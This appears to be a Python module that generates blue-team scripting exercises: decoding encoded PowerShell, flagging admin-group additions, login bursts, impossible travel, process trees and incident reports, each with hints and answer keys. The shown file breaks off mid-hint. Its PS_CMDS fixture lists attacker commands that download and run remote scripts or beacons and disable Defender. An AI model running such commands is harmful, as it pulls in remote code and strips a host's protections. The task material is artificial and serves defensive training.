"""Script Lab tasks - levels 7-10: decoding attacker tricks, time logic, correlation, real tools and reports."""
import json
from collections import Counter, defaultdict
from datetime import timedelta

from . import data as D
from .tasks_core import S, task
from .tasks_basic import _auth_distinct

# ================================================================== LEVEL 7
PS_CMDS = ["IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')", "Add-MpPreference -ExclusionPath C:\\Users\\Public",
           "Invoke-WebRequest http://203.0.113.5/beacon.exe -OutFile $env:TEMP\\b.exe", "net group 'Domain Admins' /domain",
           "Get-Process lsass | Out-File C:\\Temp\\p.txt", "Set-MpPreference -DisableRealtimeMonitoring $true"]
NORMAL_CMDS = ["C:\\Windows\\System32\\svchost.exe -k netsvcs", "\"C:\\Program Files\\Microsoft Office\\WINWORD.EXE\" /n report.docx",
               "powershell.exe -File C:\\Scripts\\backup.ps1", "C:\\Windows\\explorer.exe", "cmd.exe /c ipconfig /all",
               "\"C:\\Program Files\\Google\\Chrome\\chrome.exe\" --type=renderer"]


def _encps(rng, p):
    lines, exp = [], []
    for t in D.times(rng, rng.randint(20, 35), (5, 120)):
        host, user = f"WS{rng.randint(1, 18):02d}", rng.choice(D.STAFF)
        if rng.random() < 0.25:
            cmd = rng.choice(PS_CMDS)
            flag = rng.choice(["-enc", "-EncodedCommand", "-e", "-EnC"])
            lines.append(f"{t:%Y-%m-%dT%H:%M:%S} {host} {user} powershell.exe -nop -w hidden {flag} {D.ps_enc(cmd)}")
            exp.append(f"{host} {cmd}")
        else:
            lines.append(f"{t:%Y-%m-%dT%H:%M:%S} {host} {user} {rng.choice(NORMAL_CMDS)}")
    if not exp:
        return _encps(rng, p)
    return {"process.log": D.text(lines)}, D.text(exp)


task("enc_powershell", 7, "Unmask encoded PowerShell", "Hashing & encoding", ["regex with options", "UTF-16LE", "flag variations"],
     """process.log lines are:  TIME HOST USER COMMANDLINE...
Attackers hide PowerShell commands with -EncodedCommand (also written -enc, -e, -EnC... any case, any shortening of
-encodedcommand). The value after the flag is Base64 of UTF-16LE text.
For every such line print  HOST DECODED_COMMAND , in log order.""",
     _encps,
     {"python": [
         S("A regex finds the flag and the value after it. (?i) makes it ignore case; -e\\w* means -e followed by any letters. "
           "Print host and the Base64 value.",
           'import re\n\nwith open("process.log") as f:\n    for line in f:\n        m = re.search(r"(?i) -e\\w* (\\S+)", line)\n        if m:\n'
           '            print(line.split()[1], m.group(1))'),
         S("Decode: b64decode gives bytes; PowerShell encodes text as UTF-16 little-endian, so decode with 'utf-16-le'.",
           'import base64\nimport re\n\nwith open("process.log") as f:\n    for line in f:\n        m = re.search(r"(?i) -e\\w* (\\S+)", line)\n        if m:\n'
           '            text = base64.b64decode(m.group(1)).decode("utf-16-le")\n            print(line.split()[1], text)'),
     ], "bash": [
         S("awk: walk the fields; when one starts with -e (lowercased), print the host ($2) and the NEXT field.",
           "awk '{for (i=4; i<NF; i++) if (tolower($i) ~ /^-e[a-z]*$/) print $2, $(i+1)}' process.log"),
         S("Read each pair and decode. UTF-16LE text is ASCII with a zero byte after every letter, so tr -d '\\0' deletes the zeros.",
           "awk '{for (i=4; i<NF; i++) if (tolower($i) ~ /^-e[a-z]*$/) print $2, $(i+1)}' process.log |\n"
           "while read -r host b; do\n  echo \"$host $(echo \"$b\" | base64 -d | tr -d '\\0')\"\ndone"),
     ], "powershell": [
         S("-match fills the automatic $Matches table. (?i) is the default in PowerShell anyway.",
           "Get-Content process.log | ForEach-Object {\n    if ($_ -match ' -e\\w* (\\S+)') { \"$(($_ -split ' ')[1]) $($Matches[1])\" }\n}"),
         S("[Text.Encoding]::Unicode is UTF-16LE in .NET.",
           "Get-Content process.log | ForEach-Object {\n    if ($_ -match ' -e\\w* (\\S+)') {\n"
           "        $text = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($Matches[1]))\n        \"$(($_ -split ' ')[1]) $text\"\n    }\n}"),
     ]},
     why="-EncodedCommand is in almost every malware playbook. Decoding it shows you what the attacker actually ran.",
     bugs={"python": ('import base64\nimport re\n\nwith open("process.log") as f:\n    for line in f:\n        m = re.search(r"(?i) -e\\w* (\\S+)", line)\n        if m:\n'
                      '            text = base64.b64decode(m.group(1)).decode("utf-8")\n            print(line.split()[1], text)\n',
                      "PowerShell encodes as UTF-16LE (two bytes per letter). Decode with 'utf-16-le', not 'utf-8'.")})


def _admins(rng, p):
    lines, exp = [], []
    for t in D.times(rng, rng.randint(25, 45), (10, 400)):
        r = rng.random()
        ts = f"{t:%Y-%m-%dT%H:%M:%S}"
        if r < 0.15:
            who, by = rng.choice(D.STAFF + ["svc_backup", "tmpadmin"]), rng.choice(["jsmith", "hmoss", "svc_deploy"])
            grp = rng.choice(["Administrators", "Administrators", "Remote Desktop Users", "Backup Operators"])
            lines.append(json.dumps({"time": ts, "EventID": 4732, "Group": grp, "Member": who, "SubjectUser": by}))
            if grp == "Administrators":
                exp.append(f"{ts} {who} {by}")
        elif r < 0.6:
            lines.append(json.dumps({"time": ts, "EventID": 4624, "User": rng.choice(D.STAFF), "LogonType": rng.choice([2, 3, 10])}))
        else:
            lines.append(json.dumps({"time": ts, "EventID": 4625, "User": rng.choice(D.STAFF), "LogonType": 3}))
    if not exp:
        return _admins(rng, p)
    return {"security.jsonl": D.text(lines)}, D.text(exp)


task("new_admin", 7, "Who became an admin?", "Structured data", ["JSON lines", "nested conditions"],
     """security.jsonl is Windows Security events exported as JSON - one event object per line. Event 4732 means
"a member was added to a security-enabled local group". For every 4732 event where Group is exactly Administrators,
print  TIME MEMBER SUBJECTUSER  (who was added, and by whom), in file order.""",
     _admins,
     {"python": [
         S("Each line is its own JSON document: json.loads(line) turns one line into a dictionary.",
           'import json\n\nwith open("security.jsonl") as f:\n    for line in f:\n        e = json.loads(line)\n        print(e["EventID"])'),
         S("Test both conditions with 'and'. .get() avoids a crash on events that don't have a Group key.",
           'import json\n\nwith open("security.jsonl") as f:\n    for line in f:\n        e = json.loads(line)\n'
           '        if e["EventID"] == 4732 and e.get("Group") == "Administrators":\n            print(e["time"], e["Member"], e["SubjectUser"])'),
     ], "bash": [
         S("Two greps in a row = AND. The quotes inside the pattern are part of the JSON.",
           "grep '\"EventID\": 4732' security.jsonl | grep '\"Group\": \"Administrators\"'"),
         S("sed with three groups pulls out the values.",
           "grep '\"EventID\": 4732' security.jsonl | grep '\"Group\": \"Administrators\"' |\n"
           "  sed -E 's/.*\"time\": \"([^\"]+)\".*\"Member\": \"([^\"]+)\".*\"SubjectUser\": \"([^\"]+)\".*/\\1 \\2 \\3/'"),
     ], "powershell": [
         S("ConvertFrom-Json works on one line at a time too.",
           "Get-Content security.jsonl | ForEach-Object { $_ | ConvertFrom-Json } |\n    Where-Object { $_.EventID -eq 4732 -and $_.Group -eq 'Administrators' } |\n"
           "    ForEach-Object { \"$($_.time) $($_.Member) $($_.SubjectUser)\" }"),
     ]},
     why="A new local admin is one of the highest-value persistence signals on Windows.",
     bugs={"powershell": ("Get-Content security.jsonl | ForEach-Object { $_ | ConvertFrom-Json } |\n    Where-Object { $_.EventID -eq 4732 -or $_.Group -eq 'Administrators' } |\n"
                          "    ForEach-Object { \"$($_.time) $($_.Member) $($_.SubjectUser)\" }\n",
                          "-or keeps events that match EITHER test. You need both: -and.")})


def _user_tool(rng, p):
    lines, fails = D.auth_log(rng, succeed=False)
    user = rng.choice([f["user"] for f in fails] + D.REAL_USERS)
    nf = sum(1 for l in lines if "Failed password" in l and (f" for {user} from" in l or f" invalid user {user} from" in l))
    na = sum(1 for l in lines if f"Accepted" in l and f" for {user} from" in l)
    return {"auth.log": D.text(lines)}, f"{user} failed={nf} accepted={na}\n", [user]


task("user_tool", 7, "Build a tool: user lookup", "Tools & reports", ["command-line arguments", "reusable scripts"],
     """Turn your script into a reusable TOOL. It receives a username as its first command-line argument
(the checker runs it like:  solution.py alice ). Using auth.log print one line:
  USER failed=F accepted=A
F = "Failed password" lines for that user (including "for invalid user USER"), A = "Accepted ..." lines for that user.""",
     _user_tool,
     {"python": [
         S("sys.argv is the list of command-line words; sys.argv[1] is the first argument after the script name.",
           'import sys\n\nuser = sys.argv[1]\nprint("looking for", user)'),
         S("Count both kinds of line. Match ' for USER from' so 'bob' doesn't match 'bob2'.",
           'import sys\n\nuser = sys.argv[1]\nfailed = accepted = 0\nwith open("auth.log") as f:\n    for line in f:\n'
           '        mine = f" for {user} from" in line or f" invalid user {user} from" in line\n        if mine and "Failed password" in line:\n'
           '            failed += 1\n        elif mine and "Accepted" in line:\n            accepted += 1\nprint(f"{user} failed={failed} accepted={accepted}")'),
     ], "bash": [
         S("In a Bash script $1 is the first argument.", 'user="$1"\necho "looking for $user"'),
         S("grep -cE counts lines matching a pattern; the pattern includes $user.",
           'user="$1"\nf=$(grep "Failed password" auth.log | grep -cE "for (invalid user )?$user from")\n'
           'a=$(grep "Accepted" auth.log | grep -c "for $user from")\necho "$user failed=$f accepted=$a"'),
     ], "powershell": [
         S("$args holds the arguments; $args[0] is the first one.", "$user = $args[0]\n\"looking for $user\""),
         S("Count with Select-String patterns built from the variable.",
           "$user = $args[0]\n$f = @(Select-String -Path auth.log -Pattern \"Failed password for (invalid user )?$user from\" -CaseSensitive).Count\n"
           "$a = @(Select-String -Path auth.log -Pattern \"Accepted \\S+ for $user from\" -CaseSensitive).Count\n\"$user failed=$f accepted=$a\""),
     ]},
     why="Scripts you can re-run with different inputs become tools your whole team uses.")


def _burst(rng, p):
    n = int(p["N"])
    while True:
        rows, t0 = [], 1767225600 + rng.randint(0, 9_000_000)
        ips = [D.public_ip(rng) for _ in range(rng.randint(4, 7))]
        for ip in ips:
            t = t0 + rng.randint(0, 3000)
            for _ in range(rng.randint(3, 25)):
                t += rng.choice([1, 2, 3, 4, 30, 90, 200]) if rng.random() < 0.7 else rng.randint(1, 15)
                rows.append((t, ip, rng.choice(D.USERS)))
        rows.sort()
        best = {}
        for ip in ips:
            ts = [r[0] for r in rows if r[1] == ip]
            s, b = 0, 0
            for i in range(len(ts)):
                while ts[i] - ts[s] >= 60:
                    s += 1
                b = max(b, i - s + 1)
            best[ip] = b
        hits = sorted(((ip, b) for ip, b in best.items() if b >= n), key=lambda x: -x[1])
        if hits and len({b for _, b in hits}) == len(hits):
            return {"failures.csv": D.text(["epoch,ip,user"] + [f"{a},{b},{c}" for a, b, c in rows])}, D.text(f"{ip} {b}" for ip, b in hits)


task("burst_window", 8, "Bursts: «N» in 60 seconds", "Detection logic", ["time windows", "two pointers", "sort by two keys"],
     """failures.csv (epoch,ip,user) lists failed logins; epoch is the time in seconds. Slow guessing is noise - BURSTS matter.
For each IP find the most failures that fit inside any 60-second window (last time minus first time is less than 60).
Print  IP MOST  for every IP whose MOST is at least «N», highest first.""",
     _burst,
     {"python": [
         S("Group the times per IP (the file is already in time order).",
           'import csv\nfrom collections import defaultdict\n\ntimes = defaultdict(list)\nwith open("failures.csv", newline="") as f:\n'
           '    for row in csv.DictReader(f):\n        times[row["ip"]].append(int(row["epoch"]))\nprint(dict(times))'),
         S("Sliding window with two pointers: i walks forward; start moves up while the window is 60 seconds or wider. "
           "The window size is i - start + 1.",
           'import csv\nfrom collections import defaultdict\n\ntimes = defaultdict(list)\nwith open("failures.csv", newline="") as f:\n'
           '    for row in csv.DictReader(f):\n        times[row["ip"]].append(int(row["epoch"]))\n\nbest = {}\nfor ip, ts in times.items():\n'
           '    start = most = 0\n    for i in range(len(ts)):\n        while ts[i] - ts[start] >= 60:\n            start += 1\n'
           '        most = max(most, i - start + 1)\n    best[ip] = most\nprint(best)'),
         S("Filter and print highest first.",
           'import csv\nfrom collections import defaultdict\n\ntimes = defaultdict(list)\nwith open("failures.csv", newline="") as f:\n'
           '    for row in csv.DictReader(f):\n        times[row["ip"]].append(int(row["epoch"]))\n\nbest = {}\nfor ip, ts in times.items():\n'
           '    start = most = 0\n    for i in range(len(ts)):\n        while ts[i] - ts[start] >= 60:\n            start += 1\n'
           '        most = max(most, i - start + 1)\n    best[ip] = most\nfor ip in sorted(best, key=lambda ip: -best[ip]):\n    if best[ip] >= «N»:\n        print(ip, best[ip])'),
     ], "bash": [
         S("Sort by IP, then time, so each IP's failures are together and in order.", "tail -n +2 failures.csv | sort -t, -k2,2 -k1,1n"),
         S("awk keeps the window: t[] holds this IP's times, s is the window start. When the IP changes, report the last one.",
           "tail -n +2 failures.csv | sort -t, -k2,2 -k1,1n | awk -F, '\n"
           "  $2 != ip { if (ip != \"\" && best >= «N») print ip, best; ip = $2; n = 0; s = 1; best = 0 }\n"
           "  { t[++n] = $1; while (t[n] - t[s] >= 60) s++; if (n - s + 1 > best) best = n - s + 1 }\n"
           "  END { if (best >= «N») print ip, best }' | sort -k2,2nr"),
     ], "powershell": [
         S("Group by ip; for each group sort the epochs as numbers and slide the window.",
           "Import-Csv failures.csv | Group-Object ip | ForEach-Object {\n    $ts = @($_.Group | ForEach-Object { [long]$_.epoch } | Sort-Object)\n"
           "    $s = 0; $most = 0\n    for ($i = 0; $i -lt $ts.Count; $i++) {\n        while ($ts[$i] - $ts[$s] -ge 60) { $s++ }\n"
           "        if ($i - $s + 1 -gt $most) { $most = $i - $s + 1 }\n    }\n    [pscustomobject]@{ Ip = $_.Name; Most = $most }\n} |\n"
           "    Where-Object { $_.Most -ge «N» } | Sort-Object Most -Descending | ForEach-Object { \"$($_.Ip) $($_.Most)\" }"),
     ]},
     params=lambda rng: {"N": rng.choice([5, 6, 8])},
     why="Real brute-force rules count inside a time window - 'N failures in M seconds' - not over the whole day.")

# ================================================================== LEVEL 8
COUNTRIES = ["US", "US", "US", "US", "GB", "DE", "NG", "BR", "RU", "SG"]


def _travel(rng, p):
    h = int(p["H"])
    rows, t = [], 1767225600 + rng.randint(0, 9_000_000)
    home = {u: "US" if rng.random() < 0.8 else rng.choice(COUNTRIES) for u in D.STAFF[:8]}
    for _ in range(rng.randint(30, 50)):
        t += rng.randint(300, 9000)
        u = rng.choice(list(home))
        c = home[u] if rng.random() < 0.8 else rng.choice(COUNTRIES)
        rows.append((t, u, c))
    last, exp = {}, []
    for t, u, c in rows:
        if u in last and last[u][1] != c and t - last[u][0] < h * 3600:
            exp.append(f"{u} {last[u][1]} {c} {(t - last[u][0]) // 60}")
        last[u] = (t, c)
    if not exp:
        return _travel(rng, p)
    return {"signins.csv": D.text(["epoch,user,country"] + [f"{a},{b},{c}" for a, b, c in rows])}, D.text(exp)


task("impossible_travel", 8, "Impossible travel", "Detection logic", ["remember the previous event per user", "time math"],
     """signins.csv (epoch,user,country) lists successful sign-ins in time order. Flag 'impossible travel': a user's sign-in
from a DIFFERENT country than their PREVIOUS sign-in, less than «H» hours after it.
For each one print  USER FROM_COUNTRY TO_COUNTRY MINUTES  (MINUTES = whole minutes between the two, rounded down), in file order.""",
     _travel,
     {"python": [
         S("Keep a dictionary of each user's previous (time, country). Compare every new sign-in with it, then update it.",
           'import csv\n\nlast = {}\nwith open("signins.csv", newline="") as f:\n    for row in csv.DictReader(f):\n        t, user, c = int(row["epoch"]), row["user"], row["country"]\n'
           '        if user in last:\n            print(user, last[user], t, c)\n        last[user] = (t, c)'),
         S("Different country and less than «H» * 3600 seconds apart? // divides and rounds down.",
           'import csv\n\nlast = {}\nwith open("signins.csv", newline="") as f:\n    for row in csv.DictReader(f):\n        t, user, c = int(row["epoch"]), row["user"], row["country"]\n'
           '        if user in last:\n            pt, pc = last[user]\n            if pc != c and t - pt < «H» * 3600:\n                print(user, pc, c, (t - pt) // 60)\n        last[user] = (t, c)'),
     ], "bash": [
         S("awk arrays remember per user. ($2 in lt) tests whether we've seen this user before. int() rounds down.",
           "awk -F, 'NR>1 {\n  if (($2 in lt) && lc[$2] != $3 && $1 - lt[$2] < «H»*3600) print $2, lc[$2], $3, int(($1 - lt[$2]) / 60)\n"
           "  lt[$2] = $1; lc[$2] = $3\n}' signins.csv"),
     ], "powershell": [
         S("A hashtable of the previous sign-in per user. [math]::Floor rounds down.",
           "$last = @{}\nImport-Csv signins.csv | ForEach-Object {\n    $t = [long]$_.epoch\n    if ($last.ContainsKey($_.user)) {\n"
           "        $p = $last[$_.user]\n        if ($p.C -ne $_.country -and $t - $p.T -lt «H» * 3600) {\n"
           "            \"$($_.user) $($p.C) $($_.country) $([math]::Floor(($t - $p.T) / 60))\"\n        }\n    }\n"
           "    $last[$_.user] = @{ T = $t; C = $_.country }\n}"),
     ]},
     params=lambda rng: {"H": rng.choice([2, 3, 4])},
     why="Nobody flies from Texas to Singapore in 40 minutes. A stolen password used from abroad does.")

PROCS = ["explorer.exe", "outlook.exe", "winword.exe", "cmd.exe", "powershell.exe", "rundll32.exe", "chrome.exe", "teams.exe", "notepad.exe"]


def _tree(rng, p):
    pids = rng.sample(range(1000, 9999), 14)
    procs = [(pids[0], 4, "system"), (pids[1], pids[0], "wininit.exe"), (pids[2], pids[1], "services.exe"), (pids[3], pids[0], "explorer.exe")]
    chain = [pids[3]]
    names = ["outlook.exe", "winword.exe", "powershell.exe"]
    for i, nm in enumerate(names):
        procs.append((pids[4 + i], chain[-1], nm))
        chain.append(pids[4 + i])
    procs.append((pids[7], chain[-1], p["TARGET"]))
    for k in range(8, 14):
        procs.append((pids[k], rng.choice([pids[2], pids[3], pids[4]]), rng.choice(["chrome.exe", "teams.exe", "notepad.exe", "svchost.exe"])))
    rng.shuffle(procs)
    path = ["system", "explorer.exe", "outlook.exe", "winword.exe", "powershell.exe", p["TARGET"]]
    return {"processes.csv": D.text(["pid,ppid,name"] + [f"{a},{b},{c}" for a, b, c in procs])}, " > ".join(path) + "\n"


task("proc_tree", 8, "Trace the process tree", "Detection logic", ["parent/child links", "walking up a chain"],
     """processes.csv (pid,ppid,name) is a process list from an infected PC. ppid is the parent's pid; the process 'system'
has ppid 4, which isn't in the list (that's the top). There is exactly one «TARGET».
Print the chain of process names from the top down to «TARGET», joined with " > ", e.g.
  system > explorer.exe > ... > «TARGET»""",
     _tree,
     {"python": [
         S("Load two dictionaries: pid -> parent pid and pid -> name. Find the target's pid.",
           'import csv\n\nparent, name = {}, {}\nwith open("processes.csv", newline="") as f:\n    for row in csv.DictReader(f):\n'
           '        parent[row["pid"]] = row["ppid"]\n        name[row["pid"]] = row["name"]\ntarget = [p for p in name if name[p] == "«TARGET»"][0]\nprint(target)'),
         S("Walk UP from the target: keep looking up the parent until it's not in the list. Collect names, then reverse.",
           'import csv\n\nparent, name = {}, {}\nwith open("processes.csv", newline="") as f:\n    for row in csv.DictReader(f):\n'
           '        parent[row["pid"]] = row["ppid"]\n        name[row["pid"]] = row["name"]\npid = [p for p in name if name[p] == "«TARGET»"][0]\n'
           'chain = []\nwhile pid in name:\n    chain.append(name[pid])\n    pid = parent[pid]\nprint(" > ".join(reversed(chain)))'),
     ], "bash": [
         S("Load two associative arrays. IFS=, makes read split on commas.",
           'declare -A par nm\nwhile IFS=, read -r pid ppid name; do par[$pid]=$ppid; nm[$pid]=$name; done < <(tail -n +2 processes.csv)\n'
           'for p in "${!nm[@]}"; do [[ ${nm[$p]} == «TARGET» ]] && echo "$p"; done'),
         S("Walk up, building the chain from the front each time (so it comes out top-down).",
           'declare -A par nm\nwhile IFS=, read -r pid ppid name; do par[$pid]=$ppid; nm[$pid]=$name; done < <(tail -n +2 processes.csv)\n'
           'for p in "${!nm[@]}"; do [[ ${nm[$p]} == «TARGET» ]] && pid=$p; done\nchain=""\nwhile [[ -n "${nm[$pid]}" ]]; do\n'
           '  if [[ -z "$chain" ]]; then chain="${nm[$pid]}"; else chain="${nm[$pid]} > $chain"; fi\n  pid=${par[$pid]}\ndone\necho "$chain"'),
     ], "powershell": [
         S("Index the processes by pid in a hashtable, find the target, walk up, reverse, join.",
           "$byPid = @{}\nImport-Csv processes.csv | ForEach-Object { $byPid[$_.pid] = $_ }\n"
           "$p = ($byPid.Values | Where-Object { $_.name -eq '«TARGET»' })[0]\n$chain = @()\nwhile ($p) {\n    $chain += $p.name\n    $p = $byPid[$p.ppid]\n}\n"
           "[array]::Reverse($chain)\n$chain -join ' > '"),
     ]},
     params=lambda rng: {"TARGET": rng.choice(["rundll32.exe", "mshta.exe", "certutil.exe"])},
     why="Office spawning PowerShell spawning rundll32 is a malware story you can read straight off the tree.")


def _baseline(rng, p):
    x = int(p["X"])
    while True:
        users = rng.sample(D.STAFF, 8)
        rows, exp, ok = [], [], True
        for u in users:
            base = [rng.randint(2, 12) for _ in range(7)]
            for d, n in enumerate(base, 1):
                rows.append((f"day{d}", u, n))
            total = sum(base)
            today = rng.randint(1, 14) if rng.random() < 0.7 else rng.randint(total * x // 7 + 2, total * x // 7 + 20)
            if today * 7 == x * total:
                ok = False
            rows.append(("today", u, today))
            if today * 7 > x * total:
                exp.append(f"{u} {today}")
        if ok and exp:
            return {"logons.csv": D.text(["day,user,count"] + [f"{a},{b},{c}" for a, b, c in rows])}, D.text(exp)


task("baseline", 8, "Baseline: «X»x normal", "Detection logic", ["averages", "compare to a baseline", "integer maths"],
     """logons.csv (day,user,count) has each user's logon count for day1..day7 (the baseline) and for today.
Flag users whose TODAY count is MORE than «X» times their baseline daily average. Print  USER TODAY  in the order the users
first appear in the file.
(Tip: today > «X» * (total / 7) is the same as today * 7 > «X» * total - no decimals needed.)""",
     _baseline,
     {"python": [
         S("Sum each user's baseline days and remember today's count. dict keeps first-seen order.",
           'import csv\n\ntotal, today = {}, {}\nwith open("logons.csv", newline="") as f:\n    for row in csv.DictReader(f):\n        u, n = row["user"], int(row["count"])\n'
           '        total.setdefault(u, 0)\n        if row["day"] == "today":\n            today[u] = n\n        else:\n            total[u] += n\nprint(total, today)'),
         S("Compare with whole numbers only.",
           'import csv\n\ntotal, today = {}, {}\nwith open("logons.csv", newline="") as f:\n    for row in csv.DictReader(f):\n        u, n = row["user"], int(row["count"])\n'
           '        total.setdefault(u, 0)\n        if row["day"] == "today":\n            today[u] = n\n        else:\n            total[u] += n\n'
           'for u in total:\n    if today[u] * 7 > «X» * total[u]:\n        print(u, today[u])'),
     ], "bash": [
         S("awk: sum baseline per user, store today, remember order of first appearance.",
           "awk -F, 'NR>1 { if (!($2 in seen)) { seen[$2] = 1; order[++n] = $2 }\n  if ($1 == \"today\") td[$2] = $3; else tot[$2] += $3 }\n"
           "  END { for (i = 1; i <= n; i++) { u = order[i]; if (td[u] * 7 > «X» * tot[u]) print u, td[u] } }' logons.csv"),
     ], "powershell": [
         S("Group-Object keeps first-seen order of groups. Split each group into baseline and today.",
           "Import-Csv logons.csv | Group-Object user | ForEach-Object {\n    $total = ($_.Group | Where-Object { $_.day -ne 'today' } | ForEach-Object { [int]$_.count } | Measure-Object -Sum).Sum\n"
           "    $today = [int]($_.Group | Where-Object { $_.day -eq 'today' }).count\n    if ($today * 7 -gt «X» * $total) { \"$($_.Name) $today\" }\n}"),
     ]},
     params=lambda rng: {"X": rng.choice([2, 3])},
     why="'Unusual for THIS user' beats any fixed number: 40 logons is normal for a help desk tech and wild for the CFO.")

# ================================================================== LEVEL 9
WIN_FMT = "{t} DC01 Security 4625 An account failed to log on. TargetUserName={u} IpAddress={ip} LogonType=3"


def _normalize(rng, p):
    lines, exp = [], []
    for t in D.times(rng, rng.randint(25, 40), (2, 60)):
        u, ip = rng.choice(D.USERS), rng.choice([D.public_ip(rng), D.private_ip(rng)])
        r = rng.random()
        if r < 0.4:
            who = f"invalid user {u}" if rng.random() < 0.4 else u
            lines.append(f"{t:%Y-%m-%dT%H:%M:%S} web01 sshd[{rng.randint(1000, 9999)}]: Failed password for {who} from {ip} port {rng.randint(30000, 60000)} ssh2")
            exp.append(f"{t:%Y-%m-%dT%H:%M:%S},linux,{u},{ip}")
        elif r < 0.8:
            lines.append(WIN_FMT.format(t=f"{t:%Y-%m-%dT%H:%M:%S}", u=u, ip=ip))
            exp.append(f"{t:%Y-%m-%dT%H:%M:%S},windows,{u},{ip}")
        else:
            lines.append(f"{t:%Y-%m-%dT%H:%M:%S} web01 sshd[{rng.randint(1000, 9999)}]: Accepted publickey for {rng.choice(D.REAL_USERS)} from {D.private_ip(rng)} port 22 ssh2")
    return {"mixed.log": D.text(lines)}, D.text(["time,source,user,ip"] + exp)


task("normalize", 9, "Normalize two log formats", "Regex & parsing", ["two regexes", "one output format", "CSV output"],
     """mixed.log mixes Linux SSH failures and Windows 4625 failures (plus noise):
  2026-03-04T10:01:02 web01 sshd[4410]: Failed password for invalid user oracle from 203.0.113.9 port 51022 ssh2
  2026-03-04T10:01:09 DC01 Security 4625 An account failed to log on. TargetUserName=jsmith IpAddress=10.1.2.3 LogonType=3
Write ONE CSV with a header line  time,source,user,ip  and one row per FAILURE (source is linux or windows), in log order.""",
     _normalize,
     {"python": [
         S("Two regexes, one per format. Try each on every line and print what they capture.",
           'import re\n\nlinux = re.compile(r"^(\\S+) .*Failed password for (?:invalid user )?(\\S+) from (\\S+) port")\n'
           'win = re.compile(r"^(\\S+) .* 4625 .*TargetUserName=(\\S+) IpAddress=(\\S+)")\nwith open("mixed.log") as f:\n    for line in f:\n'
           '        print(linux.search(line), win.search(line))'),
         S("Print the header once, then a CSV row for whichever regex matched.",
           'import re\n\nlinux = re.compile(r"^(\\S+) .*Failed password for (?:invalid user )?(\\S+) from (\\S+) port")\n'
           'win = re.compile(r"^(\\S+) .* 4625 .*TargetUserName=(\\S+) IpAddress=(\\S+)")\nprint("time,source,user,ip")\nwith open("mixed.log") as f:\n    for line in f:\n'
           '        m = linux.search(line)\n        if m:\n            print(f"{m.group(1)},linux,{m.group(2)},{m.group(3)}")\n            continue\n'
           '        m = win.search(line)\n        if m:\n            print(f"{m.group(1)},windows,{m.group(2)},{m.group(3)}")'),
     ], "bash": [
         S("sed -n prints nothing by default; the p flag prints only lines where the substitution worked. Two -e expressions, "
           "one per format.",
           "echo \"time,source,user,ip\"\nsed -nE \\\n  -e 's/^([^ ]+) .*Failed password for (invalid user )?([^ ]+) from ([^ ]+) port.*/\\1,linux,\\3,\\4/p' \\\n"
           "  -e 's/^([^ ]+) .* 4625 .*TargetUserName=([^ ]+) IpAddress=([^ ]+).*/\\1,windows,\\2,\\3/p' mixed.log"),
     ], "powershell": [
         S("switch -Regex tries each pattern against each line and fills $Matches.",
           "'time,source,user,ip'\nswitch -Regex -File mixed.log {\n"
           "    '^(\\S+) .*Failed password for (?:invalid user )?(\\S+) from (\\S+) port' { \"$($Matches[1]),linux,$($Matches[2]),$($Matches[3])\"; continue }\n"
           "    '^(\\S+) .* 4625 .*TargetUserName=(\\S+) IpAddress=(\\S+)' { \"$($Matches[1]),windows,$($Matches[2]),$($Matches[3])\" }\n}"),
     ]},
     why="Every SIEM does this at ingest: many formats in, one schema out. Then one search covers all your systems.")


def _report(rng, p):
    lines, fails, c = _auth_distinct(rng, succeed=rng.random() < 0.6)
    atk = set(c)
    succ = []
    for l in lines:
        if "Accepted" in l:
            parts = l.split()
            ip, user = parts[parts.index("from") + 1], parts[parts.index("for") + 1]
            if ip in atk:
                succ.append(f"  {ip} {user}")
    out = [f"Failed logins: {len(fails)}", f"Attacker IPs: {len(atk)}", "Top 3:"] + [f"  {ip} {n}" for ip, n in c.most_common(3)]
    out += ["Successful logins from attacker IPs:"] + (succ or ["  none"])
    return {"auth.log": D.text(lines)}, D.text(out)


task("report", 9, "Write the incident summary", "Tools & reports", ["several answers in one script", "formatted report"],
     """Produce the summary your SOC lead pastes into the ticket, from auth.log. Exactly this layout:
  Failed logins: N
  Attacker IPs: M                  (distinct IPs with at least one "Failed password")
  Top 3:
    IP COUNT                       (three lines, two leading spaces, most failures first)
  Successful logins from attacker IPs:
    IP USER                        ("Accepted ..." lines whose IP is an attacker IP, log order, two leading spaces)
If there are no such successes print the line "  none" under that heading.""",
     _report,
     {"python": [
         S("One pass to count failures per IP with a Counter, and collect the Accepted lines for later.",
           'import re\nfrom collections import Counter\n\nfails = Counter()\naccepted = []\nwith open("auth.log") as f:\n    for line in f:\n'
           '        if "Failed password" in line:\n            fails[re.search(r"from (\\S+) port", line).group(1)] += 1\n        elif "Accepted" in line:\n'
           '            m = re.search(r"for (\\S+) from (\\S+) port", line)\n            accepted.append((m.group(2), m.group(1)))\nprint(fails, accepted)'),
         S("Print each section. sum(fails.values()) is the total; len(fails) is the number of distinct IPs.",
           'import re\nfrom collections import Counter\n\nfails = Counter()\naccepted = []\nwith open("auth.log") as f:\n    for line in f:\n'
           '        if "Failed password" in line:\n            fails[re.search(r"from (\\S+) port", line).group(1)] += 1\n        elif "Accepted" in line:\n'
           '            m = re.search(r"for (\\S+) from (\\S+) port", line)\n            accepted.append((m.group(2), m.group(1)))\n\n'
           'print("Failed logins:", sum(fails.values()))\nprint("Attacker IPs:", len(fails))\nprint("Top 3:")\nfor ip, n in fails.most_common(3):\n    print(f"  {ip} {n}")\n'
           'print("Successful logins from attacker IPs:")\nhits = [(ip, u) for ip, u in accepted if ip in fails]\nfor ip, u in hits:\n    print(f"  {ip} {u}")\n'
           'if not hits:\n    print("  none")'),
     ], "bash": [
         S("Save the attacker IP list once (one per line) in a variable, then build each section.",
           "ips=$(grep \"Failed password\" auth.log | awk '{print $(NF-3)}')\n"
           "echo \"Failed logins: $(echo \"$ips\" | wc -l)\"\necho \"Attacker IPs: $(echo \"$ips\" | sort -u | wc -l)\"\necho \"Top 3:\"\n"
           "echo \"$ips\" | sort | uniq -c | sort -rn | head -3 | awk '{print \"  \" $2, $1}'"),
         S("Successes: awk reads the attacker list first (NR==FNR), then the Accepted lines. Print 'none' if nothing matched.",
           "ips=$(grep \"Failed password\" auth.log | awk '{print $(NF-3)}')\n"
           "echo \"Failed logins: $(echo \"$ips\" | wc -l)\"\necho \"Attacker IPs: $(echo \"$ips\" | sort -u | wc -l)\"\necho \"Top 3:\"\n"
